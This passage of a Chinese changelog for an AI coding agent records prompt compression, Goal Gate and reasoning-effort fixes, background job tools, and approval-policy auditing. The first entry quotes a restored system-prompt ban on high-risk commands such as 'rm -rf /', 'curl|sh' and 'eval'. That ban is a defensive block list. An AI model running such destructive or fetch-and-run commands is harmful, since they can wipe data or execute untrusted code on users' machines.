- **token 口径核对**：GUI 显示的输入数取自 API `prompt_tokens`（真实结算值），准确；本地 `TokenCounter` 反而低估约 1.3–1.6×（本地口径首轮合计 9012），故 13.7k 是真实输入、问题成立。
- **MCP 排查**：用户级 `mcp_servers.json` 的 Tavily Search / Playwright 均为 `auto_connect: false`，`LazyUserMcpHub::set_configs` 只收 `auto_connect=true`，两者未连接、未注册工具，`<mcp_servers>` 段为空 —— 对 13.7k 零贡献，排除 MCP。
- **改动**（全部语义等价，不弱化功能）：
  - `context/prompt_sections.rs`：按「要求不变、表达更短」全量精简 `DEFAULT_SYSTEM_PROMPT` / `SUBAGENT_PARALLEL_SECTION` / `MEMORY_CONTRACT_SECTION` / `GUI_SURFACE_SECTION` / `PLAN_MODE_SECTION` / `PROJECT_INSTRUCTIONS_PREAMBLE`。修复两处实质回归：恢复安全硬禁令「**禁止** rm -rf /、curl|sh、eval 等高危**模式**」及 `DoS、大规模攻击`（用户草稿曾降级为「需用户明确授权」并收窄覆盖）；补回「**不要只留在中间过程**」契约。
  - `registry/mod.rs`：压缩 `read_file` / `edit_file` / `search_files` / `run_command` / `todo_write` 五个活跃工具的 schema 描述与 usage 指南文案，保留全部参数、类型、必填约束与 `intent` 注入字段。
  - `context/tests.rs`：9 处断言短语同步为新措辞，断言语义意图不变。
  - `docs/system-prompt-contract.md`：回归用例标签「下一步建议」改「具体建议」。
  - 新增 `tests/token_diagnostic.rs`：首轮基线预算守卫（本地口径上限 8400），防再次膨胀。
- **未纳入（有据）**：英文化提示词未做 —— 实测 `cl100k_base` 省 30% / `o200k_base` 省 10%，但用户实际模型为 dots / agnes / ling / GLM / DeepSeek 等国产 tokenizer（中文更省），收益不确定且需重写 10+ 中文短语断言、有行为回归风险；工具延迟化未做 —— 用户选择保持全部工具常驻。故本次未承诺降到 8k，仅做无损压缩。
- **验证**：`cargo check -p sinocode-core -p sinocode-tools`、`cargo clippy --all-targets -D warnings`（零告警）、`cargo test --lib context::tests` 160 通过、`cargo test --lib prompt_trajectory` 7 通过、`cargo test --test token_diagnostic` 通过、`check-wiring`（112 契约 0 失败）均通过；首轮基线本地口径 8585 → 8392 token。

## [1.0.597] — 2026-11-25

### 改进：TUI 顶栏/底栏次要文字调暗 + 自动更新改为退出时应用（一次重启生效）

- **样式**：顶栏次要字段（版本号/项目目录/git 分支）与 `│` 分隔符、底栏快捷键提示统一由 `Gray` 改为 `DarkGray`（正常强度、不加 DIM）。此前 DIM 在部分终端渲得发虚，改 Gray 后又被反馈「太白、太凸现」；DarkGray 是项目通行的次要色，浅色主题下由 `light_fg_override` 映射到 `LIGHT_MUTED`。新增渲染断言锁色防回退。
- **更新重启两次根因**：`apply_pending_update` 只在**启动时**调用——那次进程已把旧 exe 映进内存，替换磁盘文件不改变当前进程的版本号与代码。用户看到「已装·重启可应用」后 `/exit` 再进，进程在启动时才应用 pending，所以仍是旧版；要再退一次才加载新版。
- **修法**：在正常退出（`main_inner` 返回 Ok）时应用 pending——`/exit` 时新版即落盘，下一次启动直接加载新版。启动时的 apply 保留为崩溃/强杀兜底，提示文案区分两种时机。抽 `interactive_entry_for_update` 统一门控：headless / rpc / mcp-server / `-m` 等机器协议路径不应用、不提示，避免污染 stdout 与并发替换 exe。
- **顺带**：消除 `pixel_logo::animation_grid` 马赛克循环的 clippy `needless_range_loop` 告警。

**验证**：`cargo check -p sinocode-cli --all-targets`、`cargo clippy -p sinocode-cli --all-targets -D warnings`（零告警）、`cargo fmt --check`、`cargo test -p sinocode-cli --bin sinocode`（566 通过 / 1 ignored）、`check-wiring`（112 条）、`cargo metadata --locked` 均通过。

### 修复：纯寒暄触发 Goal Gate 续写死循环（118k 输入 / 1.5k 输出）

- **根因**：few-shot 示例自带 4 条 `role == "tool"` 假结果（统一 `name="fewshot"`），提示装配时被写入 `self.messages`；规则 2「首轮未做过工具工作」的豁免因此恒不成立，24 字符的礼貌反问被规则 6 判成「任务未完成」，同一会话连续注入 7 次续写提示（8 次推理、118,288 输入 / 1,486 输出、0 工具调用）。
- **修法**：新增 `has_real_tool_work()` 统一排除 few-shot（规则 2 / `worked_in_session` / judge 证据 / `existing_tool_result_ids` 四处共用）；首轮豁免改为「无真实工具工作 + 纯寒暄/纯问答」，动作请求仍落到规则 7，避免「首轮只回『已完成』」被静默接受；新增纯寒暄短路（放在系统变更回读之后）；规则 5/6 接 `gate_block_repeat_without_progress()`，无新工具工作时第 2 次强制放行；注入改 `user_injected` + `【Goal Gate】` 前缀并接入 `is_agent_hint` / 目标回溯，文案补「寒暄/无需工具的问答直接一句话答完」出口。
- **有意不变**：规则 5/6 维持字节口径；字节改字符会扩大拦截范围，未随本次修复一起改。
- **验证**：`cargo test -p sinocode-core --lib` 2530 通过，`cargo clippy -p sinocode-core --all-targets -D warnings` 零告警，`cargo fmt --all -- --check`、`check-wiring`（112 条契约）、`cargo metadata --locked` 均通过。新增 8 用例，含真实 `run()` 全链路（1 次推理、0 条 Goal Gate 注入）。负向实证：临时恢复旧判据并关掉寒暄短路后该用例 `FAILED`（出现 `agent-injected` 提示与第 2 条 assistant），恢复后通过。

## [1.0.596] — 2026-11-25

### 修复：DSH 对标细节回归（审批权威 / 后台作业 / 检索上下文 / 门禁）

一批「小但对」的差距收口，全部带靶向或负向实证：

- **`approval_policy=never` 改为权威策略**。此前 `never` 只在 `!has_notifier()` 分支检查，GUI/CLI 注入 notifier 后仍会弹审批，与 DSH「never 先于 answerer 派发」相反。现在在分派前确定性拒绝所有需审批操作，审计记 `decided_by=policy.never`、不落 `asked`。新增「注入 notifier + never → notifier 零调用」用例。**行为变更**：显式配置 `never` 的交互用户不再收到审批弹窗。
- **`job_output` schema 与实现对账**：schema 写「最大 4MB」而实现 clamp 到 1MB（提升方案文档也记 1MB）；改为 1MB，避免模型按 4MB 请求后被静默截断。
- **`job_kill` 不再误杀已退出作业**。此前先 `remove` 句柄再查 `finished`，而 `finished` 只有 `check/list` 会刷新——已退出但未轮询的作业被当成运行中杀掉，回不了退出码，且 60s 保留期内的 `job_output(id)` 直接失败。现在先 `try_wait` 刷新，已结束句柄留在表里；不存在 id 的错误附活跃 id 列表。
- **清掉已删除工具的提示**：超时转后台回执不再让用户/模型调用 `check_command`，改指 `job_list` / `job_output`。
- **`wait_agent` 不再报假成功**。对拼错或从未入表的 id，旧实现返回「已结束（或从未在活跃表中）」，模型会基于错误前提继续。现在区分 `Finished` / `NotActive`，后者返回失败并给出当前活跃 id，引导 `list_agents` 自我纠正。
- **检索结果 `context_before` 不再恒为 `None`**：填充同会话前驱的 UTF-8 安全摘要，不改 embedding 与 wire 行为。
- **附件去重刷新 mtime**。此前同内容重存直接短路、mtime 不更新，而裁剪恰好按 mtime 删最旧——仍被占位符引用的早期图片会在约 512 张新图后被优先淘汰，违背「压缩/导出后仍可取回」。现在去重命中时原子重写原字节以刷新 mtime。
- **文档门禁补源码引用与空语料失败**：第二遍扫描 `*.rs` 注释里的 `docs/*.md`（对照 DSH `verify-doc-refs.ts`），虚构/跨仓路径走 baseline；空扫描从 `exit 0` 改为 `exit 1`，防止「扫不到任何东西也能通过」。
- **重放夹具补字节预算场景**：新增 `image_offload_byte_budget`，用 14/16 字节 PNG 配 `max_inline_images=10` / `max_inline_image_bytes=20`，断言请求图片数 `[0,1,1]`——只按张数保留的实现会得到 `[0,1,2]` 而失败。

**验证**：`cargo test -p sinocode-sandbox` 114 通过；工具侧 `attachment` 8、`job_kill` 回归 1 通过；core 靶向（`session_search` 31、`wait_agent` 2）通过，`cargo test -p sinocode-core --lib` 2517 通过（唯一失败来自并行未提交的 extended-thinking 改动，与本轮无关）；`cargo check -p sinocode-core --lib`、`check-docs`、`check-wiring`（112 条契约）均通过。负向实证：源码里制造坏链后门禁 exit 1；旧的 `job_kill` 先删句柄顺序下新用例必失败。

### 改造：Tauri identifier 切换与数据迁移

- 应用标识符切换为 `com.sinocode.app`，与当前品牌一致；同步更新 Windows 通知 AUMID 与 NSIS 卸载清理路径。
- GUI 启动时（`tauri::Builder` 之前）新增应用数据目录迁移：旧目录不存在时整体改名，已存在时逐项合并且冲突保留新数据；迁移失败只告警、不阻断启动。
- 移除历史品牌兼容迁移模块、进程入口调用与测试用旧环境变量注入；旧品牌用户数据迁移已完成，相关代码不再需要。
- README 英文版 / 中文版移除旧品牌升级章节，只保留「旧版数据自动迁移」的中性说明。

### 修复：TUI 的 `/think` 推理强度从未进入请求

**根因**：B4 引擎归一后，TUI 的 `/think [级别]` 与快捷命令 `/fast` `/normal` `/high`
`/ultra` 只写 `App.reasoning_effort`（界面展示字段）。`EngineTurnConfig`
（`tui/engine_adapter.rs`）没有该字段，`spawn_engine_turn` 也不读它；
`_reasoning_effort` 只留在 `#[cfg(test)]` 的旧签名兼容层里带下划线未使用。
core 的真实取值路径是 `AgentLoopConfig.agent_effort_level` 的四档映射（或
`session_effort` 注册表），TUI 两条都没写。结果：命令回「已设为 high」，请求里
没有 `reasoning_effort`。`CHANGELOG` 早期「已接入 `ChatRequest`」的描述与 B4
之后的实现不符。`--effort` 启动参数在 TUI 下也被显式告警为「暂不读取」。

**改动**：

- `sinocode-core`：`AgentLoopConfig` 新增 `reasoning_effort_override: Option<ReasoningEffort>`
  （`serde(skip_serializing_if = "Option::is_none")`，默认 `None` 保持旧序列化与旧行为）。
  选它而非只靠 `session_effort`，是因为注册表键为 `session_id`，而 TUI 在会话存储
  初始化失败时 `session_id` 为 `None`，整条路径失效；config 承载则「配置即状态」。
  `effective_reasoning_effort` 优先级改为：显式覆盖 → 会话注册表 → `agent_effort_level`
  映射，三重门槛（provider 会写字段 / 模型支持 / 阶梯夹取）保持不变。
- `sinocode-cli`：`EngineTurnConfig` 增加 `reasoning_effort` 并透传到
  `agent_config.reasoning_effort_override`；`tui.rs` 提交时传入 `self.reasoning_effort`；
  `#[cfg(test)]` 兼容层把 `_reasoning_effort` 改成真实使用，旧签名测试同时覆盖该链路。
- `/think auto|default|reset` 清除覆盖，回到 `agent_effort_level` 映射——覆盖值随
  config 进引擎，没有出口就无法撤回。`/reload` 不再隐式把用户刚设的强度清空
  （此前 `reload_config` 无条件置 `None`，注释却写「仅在配置显式声明时跟随」）。
  `/help think` 用法与 `/think` 无参提示同步更新。
- `main.rs`：`--effort` 在 TUI 下不再被忽略，按与 REPL/headless 相同的字符串映射写入
  `config.agent.agent_effort_level` 后随 config 进引擎。

**验证**：新增 `test_reasoning_effort_override_reaches_request`（mock provider 捕获
`ChatRequest`，断言覆盖值 Low 优先于 Ultra→Xhigh 并真正写入请求；清除后回落 Xhigh）
与 `think_auto_clears_override`（三个别名均清除覆盖）。`sinocode-core` lib 2514 项、
`sinocode-cli` bin 553 项全通过，`clippy --all-targets` 与 `cargo fmt --check` 干净。

### 修复：扩展思考（GUI 设置 + 全部宿主）三处必然 400 的缺陷

**背景**：GUI「Agent 行为 → 扩展思考 / 思考深度」与 TUI `/think` 是两条互不相通的
通道——前者写 `config.agent.extended_thinking`（Anthropic 的 `thinking.budget_tokens`），
后者写 `reasoning_effort_override`（OpenAI 系 `reasoning_effort`）。`ladder_for`
对 Anthropic 返回空阶梯，所以 `/think` 对 Claude 永远静默失效；反之 OpenAI 的
`supports_extended_thinking` 为 false 且请求构造器不读该字段，扩展思考对 OpenAI 系
也完全无效。本次修的是扩展思考这条通道上的三处缺陷。

**缺陷 1（预算与档位脱钩）**：`set_effort_level` 只写 `enabled`/`effort_level`，不碰
`budget_tokens`；而 Anthropic 请求构造器优先用 `budget_tokens`（缺省才按 level 推导）。
GUI 每轮装配都调 `set_effort_level(state.effort_level)`，于是「显示 High、实际发旧预算」
的静默错配可复现。→ 改为同步派生 `budget_tokens`（`None` 档位则清空）。

**缺陷 2（`max_tokens` 与预算冲突）**：Anthropic 要求 `budget_tokens < max_tokens`，
但 `max_tokens` 固定取 `request.max_tokens.unwrap_or(4096)`，与预算完全独立。按目录表
实测：`claude-opus-4`(32K 上限) 配「高 32K」相等即 400；配「极高 64K」越界必 400；
`claude-haiku-3`(8K) / `claude-3-opus`(4K) 选中/高档位全部炸。→ 新增
`AnthropicProvider::reconcile_thinking_limits`（协议层最后一道保险，两处请求体共用）：
预算下限 1024，上限 `max_tokens - 1`，必要时放大 `max_tokens` 而非牺牲思考深度。

**缺陷 3（thinking 注入无模型级门禁）**：`supports_extended_thinking` 是 **provider
级**布尔值，对 Anthropic provider 恒 true。同一 provider 下切到目录 `reasoning=false`
的模型仍会注入 `thinking` → 400。对比 `effective_reasoning_effort` 的三重门禁
（provider 会写 / 模型支持 / 阶梯夹取），thinking 这条通道完全缺失模型级判定。→ 新增
`AgentLoop::effective_thinking_config`：模型目录判 `reasoning`（**未登记模型放行**，
不误伤自定义网关用户）+ 预算按 `effective_max_output_tokens` 夹取 + 夹取时 `warn!`。
三处注入点（`step_infer` 直连、`step_infer` 路由、`run_single`）统一改走该方法。

**GUI 文案**：思考深度四档把硬编码的 `4K/10K/32K/64K，Opus 专用` 括号内容去掉——
这些数值本就随模型上限变化（同一 Claude 系从 4K 到 64K 不等），写死会直接误导。
说明改为「实际预算会按当前模型的最大输出自动调整」。

**验证**：`sinocode-models` 新增 3 项（预算永不 ≥ `max_tokens`、关闭时不改动
`max_tokens`、派生预算受上限约束）；`sinocode-core` 新增 2 项
（`test_effective_thinking_config_gates_on_model_and_clamps_budget` 覆盖 4 个模型 +
未登记放行，`test_set_effort_level_syncs_budget_tokens` 覆盖档位同步与 None 清空）。
全量：models 418、core 2516、cli 553 项全通过；`clippy --all-targets` 与
`cargo fmt --check` 干净；GUI `tsc --noEmit` 通过。

### 改造：移除 GUI 思考强度控件，改为按任务难度自动定档

**动机**：设置页同时摆着「努力级别」（Fast/Normal/High/Ultra，动子代理并发）与
「扩展思考 + 思考深度」（Anthropic 的 thinking budget）两组控件，都叫「思考/努力」，
且后者是**全局单值**。一个值适配所有模型必然越界——同是 Claude 系，输出上限从
4K(`claude-3-opus`)到 64K(`claude-opus-4-6`)不等。用户无法理解差别，设了又可能报错。
按用户决策：**删掉这两组控件，让思考强度按任务难度自动决定**。

**改动**：

- `Settings.tsx`：删除「扩展思考」开关与「思考深度」下拉（含联动条件渲染），
  清理 `savingKey` 联合类型中的两个键。
- `StatusBar.tsx`：删除「思考」选择器（它写的是同一份 `config.agent.extended_thinking`，
  留着等于把"全局开关"换个地方继续误导），同步移除 `EffortLevel` 类型、
  `EFFORT_LABELS`/`EFFORT_LEVELS`、回读与写入回调、`effort-changed` 监听分支、
  点击外部关闭逻辑。
- `ExtendedThinkingConfig::default()`：`enabled` 由 `false` 改为 `true`。
  开关删掉后若默认仍关闭，Anthropic 系用户会**永久失去**扩展思考，而 OpenAI 系
  经 `agent_effort_level` 默认就有 Medium 档——两条通道默认必须一致。
  `budget_tokens` 保持 `None`，语义改为「未显式定档」。
- 新增 `AgentLoop::effective_thinking_level()`：显式定档 > 按任务难度自动 > 配置默认。
  以 `budget_tokens.is_none()` 区分「未定档」与「显式定档」（后者由
  `set_effort_level` 同步写入派生预算）。
- 新增 `heuristics::effort_level_for_task()` + `estimate_task_complexity()`：
  复用项目已有的加权关键词/否定语境/规模信号判定，映射
  Simple→Low / 中等→Medium / 复杂→High；「全面检查整个项目」这类经
  `is_broad_decomposable_task` 直接判 High。**只定档不越权**——仍要过模型能力
  门禁与上限夹取。
- **修正一处真缺陷**：`effective_thinking_config` 原来直接读 `self.provider`
  判协议能力，但路由分支实际用的是 `route()` 选出的 provider（二者可能不同，
  正是 B1 修过的坑）。改为由调用点传入 `provider_supports_thinking`。
- **修正一处预算错配**：自动定档改到 Low/High 时，原逻辑仍取显式定档遗留的
  `budget_tokens`，会出现「档位 High 却发 10K」。改为自动定档一律按新档位重新派生。
- `effort::set_effort_level` 新增 `auto` 档：清除显式定档、恢复自动定档。
  斜杠命令提示同步（不再提「状态栏同步」）。

**验证**：`sinocode-core` 新增 3 项——`test_effort_level_for_task_maps_difficulty_to_level`
（简单/复杂/全项目审查/空输入/否定语境）、`test_effective_thinking_level_respects_explicit_choice`
（自动定档不夺显式选择、不复活显式关闭）、`test_auto_level_derives_budget_from_new_level`
（Low→4K、High→32K 且不被旧预算污染）。全量：models 418、core 2521、cli 553、
tools 778 项全通过；`clippy --all-targets`、`cargo fmt --check` 干净；
GUI `tsc --noEmit` 与 `cargo check -p sinocode-gui` 通过。

### 补完：闭环升档 + 配置层显式定档语义

**闭环升档**（前一批留的已知边界）：新增 `heuristics::escalate_effort_on_stall`，
用已有的跨轮状态 `state.consecutive_tool_failures` 与 `state.iteration` 在自动
定档基础上**只升不降**地加一档：

- 连续工具失败 ≥3 → 升一档（Low→Medium、Medium→High）；
- 连续失败 ≥6 或迭代 ≥12 → 至少 High；
- **High 封顶**，不越 `XHigh`（Claude 侧 64K 输出额度在多数模型上会被夹取，
  收益递减而 400/成本风险明显）；
- 显式 `None`（用户主动关思考）不被升档复活。

之所以只升不降：现有信号只能说明「卡住了」，不能说明「变简单了」；误降会导致
反复试错，反而更慢更贵。单次失败不升档——那属正常试错，否则每个任务都会迅速
爬到 High，等于取消该机制。

**配置层显式定档语义**（本批发现的真缺陷，由自动定档引入后暴露）：
`AgentLoop::effective_thinking_level` 用 `budget_tokens.is_some()` 区分「显式定档」
与「未定档」。此前多处只写档位不写预算，设置会被自动定档**静默覆盖**：

- `sinocode-cli` 的 `/config set agent.thinking_effort_level`：补齐派生预算写入，
  新增 `auto` 清除显式定档。同时修正一处**会导致不落盘**的缺陷——原实现若在该
  分支提前 `return`，会跳过 match 之后的统一 `save_to`。
- GUI `set_config` 的 `thinking_effort_level`：同样补齐预算同步 + `auto`，
  并在 `none` 档清空预算（避免「既定档又带预算」的矛盾态）。
- GUI `set_config` 的 `extended_thinking_enabled`：**不再顺手写入 `budget_tokens`**
  ——仅拨动开关不该把档位钉成固定值，否则自动定档从此失效；关闭时清空档位与预算。

**验证**：新增 `test_escalate_effort_on_stall_bounds`（单次失败不升、3/6 次升档、
迭代兜底、High 封顶、None 不被复活、无信号不降档）。全量：models 418、core 2522、
cli 553、tools 778 项全通过；`clippy --all-targets`、`cargo fmt --check` 干净；
GUI `tsc --noEmit` 与 `cargo check -p sinocode-gui` 通过。

### 修复：移除 `/think` 遗留的 `effort-changed` 事件

状态栏「思考」选择器随自动定档一并删除后，前端不再有 `effort-changed` 监听分支，
但后端 `apply_effort` 仍在发该事件。`gui/src/utils/slashUiBridge.test.ts` 逐条校验
「后端发出的 slash-ui 动作在前端都有人接」，这条遗留直接让发布质量门失败——正是
该测试要防的「发了没人接」。已删除该 `send_ui` 调用，回显由 `emit_system_event`
承担。验证：前端全量 491 项通过，`tsc --noEmit` 干净。

### 改进：REPL / TUI 徽标加入启动动画与空闲重播

像素机器人徽标不再是纯静态图：启动时播放一次动画，按「马赛克逐块显现 →
跳两下 → 眨眼两下 → 静止」收尾（20 帧，90ms/帧，约 1.8s）。

- **统一帧源**：`pixel_logo::animation_grid(frame)` 生成纯函数帧，TUI 与 REPL
  共用同一条渲染管线，静止帧与原有静态横幅逐字节一致（收尾无跳变）。
  马赛克阶段未揭示的 tile 连背景一起填青/琥珀噪点，随 tile 揭示逐块溶解成
  机器人——单色终端同样能看到显现过程，而不只是颜色闪烁。
- **REPL**：`should_show_banner` 分支逐帧打印并用光标上移覆盖重绘，播完停在
  静态横幅；无色彩终端（NO_COLOR / dumb）与设了 `SINOCODE_NO_ANIM` 时退回静态，
  避免在机器可读输出路径留下光标控制乱码。
- **TUI**：`App.splash: SplashAnim` 持有状态，欢迎页按当前帧渲染；事件循环在
  空态下检测到「距上次输入满 3 分钟」自动重播一次，用户任意按键/粘贴/点击
  即重置计时，动画播放期间的输入不打断当前播放。重播触发时同步刷新基准，
  避免播完立刻循环重播。

**验证**：帧生成器与状态机单测覆盖马赛克单调性、跳跃位移、眨眼闭合、静止帧
等价、空闲重播与输入重置；`cargo check -p sinocode-cli --all-targets`、
`cargo fmt --check`、`check-wiring`（112 条契约）通过，`cargo test -p sinocode-cli
--bin sinocode` 564 项全通过。期间修复一处测试自身死循环（固定 `now` 驱动
`tick` 致步长恒为 0）。

## [1.0.595] — 2026-11-24

### 清理：删除死代码 `session_log.rs`（G24 / P1-5）

**来源**：差距矩阵 G24——`set_session_log` 全仓零调用，`SessionLog::` 只出现在自身测试，
因此 12 处 `log_entry(...)` 恒为 no-op，文档里「append-only 审计日志」能力名不副实。

- 删除 `crates/sinocode-core/src/session_log.rs`（417 行）及其 `pub use`。
- 删除 `AgentLoop.session_log` 字段、`set_session_log` / `session_log` / `log_entry`
  三个访问器，以及 12 处调用点（用户/助手消息、工具结果、压缩事件）。
- 运行时审计仍由 `sinocode-sandbox::audit`（审批审计对）与 `session_entry_log`
  （条目树导出）承担，能力没有减少；`decision_journal` 的注释同步修正。
- 注：该模块此前**没有**进零引用棘轮基线——`lib.rs` 的 `pub use session_log::…`
  被扫描器当成引用，这正是「re-export 假阳性」的典型；删除后基线不变（29 条）。

### 门禁：性能预算进 CI（P1-3）

- 既有 `perf_concurrent`（50 并发读 / 10 并发写 / 20 独立 executor 搜索）与
  `perf_large_file`（10k 行读/搜、HTML 转换）都是 `#[ignore]` 基准，此前**从不进 CI**。
- 新增 `Perf Budgets (tools)` job，用 `--ignored` 跑这些带硬上限的用例；
  预算可通过 `SINOCODE_PERF_BUDGET_MULTIPLIER` 缩放，CI 设 3 倍以适配共享 runner，
  仍能拦住「并发退化为串行」「搜索退化为 O(n²)」这类数量级回归。

### 修复：token 热路径回归（自己引入的）

- `estimate_context_tokens` 之前改为委托 `measure_context`，导致**每轮热路径**
  也生成 per-message `Vec`——与函数注释「热路径不付这份分配」相反。
- 恢复热路径独立求和（与 `measure_context` 同口径），per-message 表只在
  `/context` 诊断时生成；同口径由既有测试锁死。

### 修复：目标工具语义与注释一致

- `create_goal` 的拒绝条件只针对**已显式注册的 GoalCondition**；`root_goal` 会由首条
  用户消息自动派生，因此 create/update 会把它替换为模型显式目标。原注释写成
  「不覆盖已有目标」，与实际行为不符，现按真实语义修正并补充 CHANGELOG 说明。

### 修复：`job_output` stderr 分页与附件写入竞态

- `job_output` 现在同时返回 `stderr_has_more` / `stderr_next_offset`，文本提示可直接
  接着读，不必靠猜；stdout/stderr 仍共用同一 `offset`（接口保持简单）。
- `AttachmentStore::store_image` 的临时文件改为 `pid + 纳秒` 唯一名；rename 撞上
  「目标已存在」按成功处理（内容寻址、内容相同），避免并发卸载同一张图时误报失败。

### 修复：发布脚本对已删除 .rs 文件的两处误判

- `publish.ps1` 的「只格式化本次改动」检查把 `git status` 中的**已删除文件**也送进
  `rustfmt --check`，删除 `session_log.rs` 后预检直接失败；
  提交阶段又把同一个已删除路径送给 `git add --`，报 `pathspec did not match`。
- 改为：rustfmt 只检查仍存在的 `.rs`；已消失的路径只对仍在索引中的文件走
  `git add -u`（已 `git rm` 的删除无需再 add）。

### 修复：用量账本测试的跨模块并发污染

- `cargo test --workspace --lib --bins` 偶发失败：`usage_accounting` 的「空账本」断言
  被并发的 AgentLoop mock usage 写入污染（同一进程内另一个测试把 `SINOCODE_HOME`
  指向自己的 tempdir，其它测试顺路写进去）。core 单测连跑 10 次可复现约 2 次失败。
- 修复：core 单测构建加**线程局部写入闸门**，只有 `usage_accounting` 隔离用例
  （`setup_isolated_home`）所在的线程允许 `record_usage` 落盘；其它测试的 mock usage
  一律丢弃。同时让 `TempDir` 活到用例结束（原先 `.0` 取 guard 时立即删除目录）。
- 验证：core 单测连续 15 次全绿，workspace `--lib --bins` 全绿。

### 新增：内容寻址附件仓库 + `read_attachment`（图片卸载的恢复闭环）

**来源**：上一版图片卸载的已知边界——卸载后原图只能靠 `read_file` 重新读原文件，
压缩/导出后可能再也找不回。

- 新增 `crates/sinocode-tools/src/attachment_store.rs`：按
  `sha256(base64)` 的内容寻址仓库（`<data_local>/sinocode/attachments/<id>.json`），
  同一张图天然去重；`SINOCODE_ATTACHMENTS_DIR` 可改目录；写入后按文件数保留最近 512 个。
- `image_offload` 卸载图片时先把原图写入仓库，占位符带
  `read_attachment(attachment_id="<id>")`；写入失败则退化回「用 read_file 重读」提示。
- 新增延迟工具 `read_attachment`：按 id 取回原图并以多模态内容返回；
  非法/不存在的 id 返回结构化失败，不做路径穿越。
- 三个真实消费点：卸载写入、工具取回、执行器分派；新增 3 条接线契约。
- 快照 `image_offload_keeps_newest` 增加断言：请求文本里必须出现 `read_attachment`。

### 新增：子代理控制面（list_agents / send_message / wait_agent / interrupt_agent）

**来源**：差距矩阵 G13——此前只有 `run_subagents_parallel` 一次性派发，无法追问、
等待或中断运行中的子代理。

- `list_agents`：复用 `SubagentManager::list_active`，返回 id/名称/状态/嵌套深度。
- `send_message`：新增父→子无界收件箱，消息在子代理**下一轮推理前**以 user 身份注入；
  不打断进行中的推理，因此不会破坏 tool_call/tool_result 配对。
- `wait_agent`：轮询活跃表直到子代理结束，默认 60s、最多 600s。
- `interrupt_agent`：复用已有 `cancel()` 与取消令牌。
- 执行在 AgentLoop 层拦截（`agent/subagent_control.rs`），与 `run_subagents_parallel`、
  `memory_*` 同构；registry 只登记元数据，全部进延迟池。
- **边界**：仅内联（Inline）子代理支持消息；Fork 进程模式没有活通道，
  `send_message` 明确报不支持而不是静默丢消息。
- 新增 3 条接线契约；延迟工具清单 15 → 19。

### 配置：`approval_policy` 正式接线（config.toml / CLI / GUI）

- `[sandbox].approval_policy = "ask" | "never"` 进入 `SinoCodeConfig`，默认 `ask`。
- CLI 的 `build_sandbox_guard` 与 GUI 的 `build_sandbox_config` 都把它映射到运行时
  `SandboxConfig`；不再是只能靠 `SINOCODE_APPROVAL_POLICY` 环境变量的隐藏开关。
- 优先级：环境变量 > 配置文件 > 默认 `ask`（环境变量仍用于临时排障）。
- 新增配置解析与 CLI 映射两条测试；GUI 未加可视化开关，用户可手改 `config.toml`。

### 新增：目标工具（create_goal / get_goal / update_goal）

- 复用 `root_goal` 与 `GoalCondition`（CLI `/goal`、Goal Gate 的同一份状态），不新建目标存储。
- `create_goal` 在已有**显式 GoalCondition** 时拒绝，避免静默覆盖用户 `/goal` 设置；
  `root_goal` 可能由首条用户消息自动派生，create/update 会把它替换为模型显式目标。
  `update_goal` 可改描述/条件或 `clear`。
- 执行在 AgentLoop 层拦截，registry 只登记元数据并进延迟池；新增 2 条接线契约。

### 改进：token 计量统一（`/context`）

- 新增 `token_counter::measure_context`：与热路径 `estimate_context_tokens` **完全同口径**
  （usage 锚点优先、缺失回退词法），额外给出每条消息的价格与 `anchor_used`。
- CLI `/context` 改为读取 `AgentLoop::measure_context()`，显示当前估算、压缩阈值、
  计量口径与最大消耗的 3 条消息；不再只显示累计用量。
- GUI `/context` 不再用 `字符数 / 3` 的粗估，消息走同一套 core 词法计量；工具定义也改用
  `TokenCounter::count_tokens`（`/tools-audit` 同步），并明确标注「不含系统提示」——
  GUI 只有聊天历史、没有 AgentLoop 锚点，数字与 CLI 不必相等。
- 热路径保持原样：每轮多次触发仍只取 total，不付出 per-message Vec 分配。

### 修复：`sinocode-tools` 的跨平台测试（ubuntu CI / 覆盖率编译失败）

- `executor/tests/part2.rs` 中 3 个 `#[cfg(unix)]` 测试仍在调用早已删除的
  `execute_file_permissions` / `execute_symlink`，Windows 上因 cfg 不编译而长期未暴露；
  Ubuntu 上 `cargo test` 直接编译失败。
- 另有 8 个测试把 Windows 路径/权限语义写成了跨平台断言（`E:/proj` 白名单、
  `E:\` 大小写归一、读目录返回 PermissionDenied、shell 循环命令等），在 Linux 必失败。
- 处理：删除 3 个失效测试；把 Windows 专属断言放回 `#[cfg(windows)]` 测试/代码块。
  Linux 上 `sinocode-tools` 现为 **755 passed / 0 failed**。

## [1.0.594] — 2026-11-24

### 新增：后台作业控制工具（job_list / job_output / job_kill）

**来源**：`docs/dsh-gap-analysis-2026-11-23.md` G8 —— 执行器早有后台进程表
（`list_background_processes` / `check_background_process` / `kill_background_process`），
但模型只能靠回执里的 PID + 日志路径手工 `read_file` + `taskkill`，作业容易丢。

- `job_list`：列出当前会话 executor 下的后台作业（id / OS pid / 命令 / 运行状态 / 退出码）。
- `job_output`：读取 stdout/stderr 与退出码，支持 `offset` / `max_bytes` 分页，
  返回 `next_offset`；按 UTF-8 字符边界切分，不会切碎多字节字符。
- `job_kill`：终止作业**整个进程树**（复用 Job Object / 进程组实现），幂等：
  作业已结束时返回退出码而不是报错。
- 三者全部注册进**延迟池**（`deferred`），不占每轮输入 token；首次调用时由执行器自动装载。
  `registry/tests.rs` 的冻结清单同步更新（16 → 19 个内置工具，11 → 14 个按需工具）。
- 接线契约新增 `job-tools-registry` / `job-tools-dispatch`，防止注册或分派被删。

### 安全：审批审计对 + fail-closed 策略

**来源**：同上 G2/G4 —— 无 UI 应答者时 `guard_operation` 会回退 `check_operation`
（非 strict 模式下未知命令返回 `Approved`），属静默放行；审计只有一条终态，崩溃后无法复盘。

- 新增审计字段 `approval_phase`（`asked` / `decided`）与 `decided_by`
  （`user` / `timeout` / `queued` / `policy.auto_allowed` / `policy.auto_approve_low_risk` /
  `policy.no_answerer_fallback` / `policy.never` / `hard_deny` / `once_grant`）。
- 派发给应答者前先落 `asked`（`result = Pending`），与 `decided` 共享
  `permission_request_id`；崩溃后「有 asked 无 decided」即为未决请求证据。
- 新增 `SandboxConfig.approval_policy`（`ask` 默认 / `never`）。`never` 下无应答者时
  **直接拒绝**，不再回退 `check_operation`。可用环境变量
  `SINOCODE_APPROVAL_POLICY=never` 在 headless/CI 启用；默认行为不变。
- `deny_stats` 只统计 `Denied`，`asked` 不计入检查次数；`AuditFilter` 新增 `phase` 过滤。
- 旧审计日志因 `serde(default)` 仍可反序列化，CSV/JSONL 新列追加在末尾。

### 工程：文档链接门禁（CI）

